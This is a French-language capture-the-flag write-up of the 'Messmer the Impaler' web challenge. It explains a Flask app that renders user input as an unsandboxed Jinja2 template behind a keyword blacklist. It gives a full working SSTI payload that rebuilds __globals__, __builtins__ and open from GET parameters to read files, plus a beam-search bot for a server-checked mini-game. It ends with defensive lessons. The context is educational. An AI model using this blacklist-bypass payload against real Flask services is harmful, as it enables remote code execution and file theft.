# Elden Lord: Messmer the Impaler — web (id 112, dynamic)

## Contexte et énoncé

> Don the armor that does not burn, and stand before Messmer in the Shadow Keep.
> His flame reads aloud what is written before it, yet recoils from every blasphemy.
> Speak a decree pure enough to pass the wards, and sharp enough to bite.

**Auteur :** al coach  
**Service :** https://web-elden-lord.challenges.bsides.shellmates.club  
**Fichier :** `dist.zip` (application Flask complète)

L'application Messmer est un service Flask minimal :

- `GET /` : présentation ;
- `POST /decree` : prend un champ `decree`, vérifie une liste de mots interdits, puis le rend comme un template Jinja2 avec `request` dans le contexte ;
- le flag est dans `/srv/flag.txt` (écrit au démarrage depuis la variable d'environnement `MESSMER_FLAG`).

Sur le déploiement live, Messmer est intégré au monde *Shadow of the Erdtree* : on y accède depuis le Shadow Keep après avoir obtenu la **Berserker Armor** au Furnace. Le service live expose le même endpoint via le proxy :

```text
POST /lands-between/api/messmer/decree
```

avec un corps JSON `{"decree": "..."}` ; les paramètres de requête (`?x=...&cmd=...`) sont transmis au service Flask, ce qui est indispensable pour la suite.

## Analyse du code Flask

```python
env = Environment()

WARDS = [
    "{{", "}}",
    "_", ".", "[", "]", "'", '"', "\\", "~",
    "class", "base", "mro", "subclass", "global", "builtin", "import",
    "os", "popen", "system", "subprocess", "eval", "exec", "open", "read",
    "flag", "config", "self", "lipsum", "cycler", "url", "flashed",
    "getattr", "char", "chr",
]

def warded(s: str):
    low = s.lower()
    return next((w for w in WARDS if w in low), None)

@app.post("/decree")
def decree():
    d = request.values.get("decree", "")
    bad = warded(d)
    if bad is not None:
        return {..., "warded": True, ...}, 400
    ...
    out = env.from_string(d).render(request=request)
    return {"speaker": "Messmer, the Impaler", "flame": out}
```

C'est un **SSTI Jinja2 non sandboxé** (`Environment()`), mais extrêmement bridé :

- `{{` et `}}` sont interdits (donc `{{ ... }}` impossible) ;
- `_`, `.`, `[`, `]`, guillemets simple/double, antislash, `~` sont interdits : impossible d'écrire directement `__class__`, un underscore, un point, un littéral de chaîne ou un accès par index ;
- les mots `class`, `base`, `mro`, `subclass`, `global`, `builtin`, `import`, `os`, `popen`, `system`, `subprocess`, `eval`, `exec`, `open`, `read`, `flag`, `config`, `self`, `lipsum`, `cycler`, `url`, `flashed`, `getattr`, `char`, `chr` sont bloqués en casse insensible.

Le contrôle ne porte que sur `decree`. Les **paramètres GET** (`request.args`) ne sont pas filtrés, et `request` est passé au template. Le commentaire dans le code live (`/srv/app.py`, lisible via l'exploit) résume l'intention : parler via `{% print(...) %}`, faire passer les chaînes interdites par les paramètres GET, construire des chaînes avec `dict|join`/`dict(...)|list|first` et remonter par `|attr` jusqu'à `os.popen` ou `open`.

## Contournement des wards

### 1. Sortir du texte sans `{{ }}`

Jinja2 accepte les balises d'instruction `{% ... %}` et, en standard, l'instruction `{% print(expr) %}` :

```jinja2
{% print(7*7) %}
```

`{{` et `}}` ne sont donc pas nécessaires : on peut exécuter des `{% set ... %}` et afficher avec `{% print(...) %}`. Aucun de ces caractères n'est bloqué.

### 2. Fabriquer des chaînes sans guillemets ni underscore

Le filtre Jinja `dict(a=0)|list|first` renvoie la chaîne `"a"` (les clés d'un dict Python conservent l'ordre d'insertion). On peut donc créer n'importe quel identifiant fait de lettres minuscules/chiffres **sans jamais écrire de guillemets** :

```jinja2
{% set getstr = dict(get=0)|list|first %}  {# "get" #}
```

Pour les chaînes interdites (avec `_`, `.`, ou contenant `class`, `builtin`, `open`, `read`, `flag`...), on les place dans les **paramètres GET** de la requête, par exemple :

```text
?m=application&fn=__func__&gl=__globals__&get=get&bi=__builtins__
 &o=open&p=/srv/flag.txt&r=read&s=strip
```

On récupère `request.args.get` avec des filtres `|attr` et `dict(...)|list|first` :

```jinja2
{% set G = request|attr(dict(args=0)|list|first)|attr(dict(get=0)|list|first) %}
```

Ici `dict(args=0)|list|first` vaut `"args"` et `dict(get=0)|list|first` vaut `"get"` ; `|attr` fait un `getattr` dynamique (le mot `getattr` n'apparaît pas, seul le filtre `attr` est utilisé). `G` est donc la méthode liée `request.args.get`.

### 3. Chaîne d'objets jusqu'à `open`

Dans le template rendu par Flask, `request` est l'objet requête. En Jinja non sandboxé :

```text
request.application        -> méthode liée (Request.application de Werkzeug)
  .__func__                -> fonction Python sous-jacente
  .__globals__             -> dictionnaire global du module (contient __builtins__)
  ['__builtins__']         -> dict des builtins
  ['open']                 -> fonction open
```

Toutes ces chaînes (`__func__`, `__globals__`, `__builtins__`, `open`, `/srv/flag.txt`, `read`, `strip`) sont lues depuis les paramètres GET, donc le corps `decree` ne contient aucun mot/char interdit. Le payload final est :

```jinja2
{% set G=request|attr(dict(args=0)|list|first)|attr(dict(get=0)|list|first) %}
{% set gk=G(dict(get=0)|list|first) %}
{% set gl=request|attr(G(dict(m=0)|list|first))|attr(G(dict(fn=0)|list|first))|attr(G(dict(gl=0)|list|first)) %}
{% set bi=gl|attr(gk)(G(dict(bi=0)|list|first)) %}
{% set op=bi|attr(gk)(G(dict(o=0)|list|first)) %}
{% set raw=op(G(dict(p=0)|list|first))|attr(G(dict(r=0)|list|first))() %}
{% set out=raw|attr(G(dict(s=0)|list|first))() %}
{% print(out) %}
```

Vérification locale du nombre de caractères : 416, et aucun élément de `WARDS` n'apparaît (contrôle fait par script). Le rendu local lit un fichier de test et affiche `shellmates{LOCAL_MESSMER_TEST}`.

## Accès live : Furnace, Shadow Keep et Messmer

Sur le déploiement live, Messmer n'est pas nu : il se trouve dans le monde *Shadow of the Erdtree* derrière `/lands-between`.

1. Créer un compte Tarnished et se connecter (cookie de session).
2. La page `/lands-between/shadow-keep` affiche un terminal « Speak a decree into the flame » qui appelle `POST /lands-between/api/messmer/decree`. Tant que l'armure n'est pas obtenue, le serveur répond :

   ```json
   {"speaker":"Messmer, the Impaler",
    "message":"Mongrel. Iron will not hold against my flame. Win the armor that does not burn, at the Furnace, ere thou standest before me."}
   ```

3. **Furnace** (`/lands-between/furnace`) est un mini-jeu déterministe (combat contre un golem, 3 phases). Le client et le serveur partagent `furnace-sim.js` ; le client envoie seulement un RLE des touches tenues par tick et un hash d'état. On peut donc exécuter la simulation en Node, faire une recherche en faisceau (*beam search*) sur les entrées possibles pour gagner, puis soumettre le log à `/lands-between/api/furnace/finish`.
   - Le serveur vérifie aussi le temps réel : soumettre trop tôt donne *« Time ran too fast in the Shadow »*, trop tard *« Time ran too slow in the Shadow »*. Il faut attendre `ticks/60 + ~1 s` entre `begin` et `finish`.
   - Scripts fournis : `challenges/web/elden-lord-messmer-the-impaler/furnace-sim.mjs` (copie exacte de la logique serveur), `furnace_solve.mjs` (solveur beam search, ~160 de largeur, manche 3 phases, hash final), et l'orchestrateur `solve.py`.
   - Exemple de sortie du solveur : `status=won ticks=10771 hash=9afc...`, puis `finish` répond `{"ok":true,"phase":1,"won":1,"armor":true,"ticks":10771,"hp":2}`.

4. Une fois l'armure obtenue, le Shadow Keep accepte les décrets. On envoie le payload SSTI via l'endpoint live avec les paramètres GET en query string (comme dans `solve.py`) :

```python
q = {
  "m": "application", "fn": "__func__", "gl": "__globals__",
  "get": "get", "bi": "__builtins__", "o": "open",
  "p": "/srv/flag.txt", "r": "read", "s": "strip",
}
r = s.post(
    BASE + "/lands-between/api/messmer/decree",
    params=q,
    json={"decree": PAYLOAD},
)
```

Réponse réelle :

```json
{"flame":"shellmates{m3ssm3r_th3_1mp4l3rs_fl4m3}","speaker":"Messmer, the Impaler"}
```

Le fichier `/srv/flag.txt` contient bien le même flag (avec un saut de ligne, retiré par `strip()`). L'auteur a aussi laissé dans le pod `/srv/notes.txt` et `/srv/proxy_source.zip` (source du proxy `EldenPortalProxy`) ; via la même RCE Jinja2 on peut lire `env` (`MESSMER_FLAG=shellmates{m3ssm3r_th3_1mp4l3rs_fl4m3}`) et `app.py`, ce qui recoupe le flag.

## Résolution / flag

```text
shellmates{m3ssm3r_th3_1mp4l3rs_fl4m3}
```

## Pourquoi ça marche / leçons débutant

- **Une blacklist de sous-chaînes n'est pas un bac à sable** : Jinja2 dispose de balises `{% ... %}`, de filtres (`attr`, `dict`, `list`, `first`), de l'instruction `print`, et le contexte contient `request`. Même sans `{{`, `_`, `.`, guillemets, crochets ni mots sensibles dans le texte du template, on peut reconstruire et appeler des objets arbitraires.
- **Le canal hors template (query string)** : le filtre ne s'applique qu'à `decree`. Mettre les chaînes interdites dans les paramètres GET et les lire via `request.args.get` est un contournement classique des WAF naïfs.
- **Chaîne `attr` et dictionnaires** : `dict(x=0)|list|first` fabrique un littéral de chaîne sans guillemets, et `|attr(nom)` fait un `getattr` dynamique sans écrire `getattr`. On remonte ensuite une chaîne d'attributs Python standard (`application -> __func__ -> __globals__ -> __builtins__ -> open`).
- **Ne jamais rendre un template fourni par l'utilisateur** avec un environnement non sandboxé ; utiliser `SandboxedEnvironment` (et encore, ce n'est pas une garantie absolue), valider les entrées, et ne pas exposer `request` ou des objets Python dans le contexte du template.
- **Mini-jeu déterministe** : quand le serveur rejoue exactement le même code JS que le client avec un seed connu, on peut jouer le jeu localement avec un bot/beam search, extraire l'état interne (positions, HP, timing des attaques) et produire un log gagnant. Penser à respecter la contrainte de temps réel du serveur (`ticks/60`), sinon le run est refusé.
- **Reconnaissance croisée** : la RCE dans le conteneur Messmer permet de lire son environnement et les fichiers laissés dans `/srv` (`notes.txt`, `proxy_source.zip`) : cela a permis de comprendre l'architecture live (proxy EldenPortalProxy, Omen Gate pour le challenge Protectors voisin, cache `/archive`, etc.).
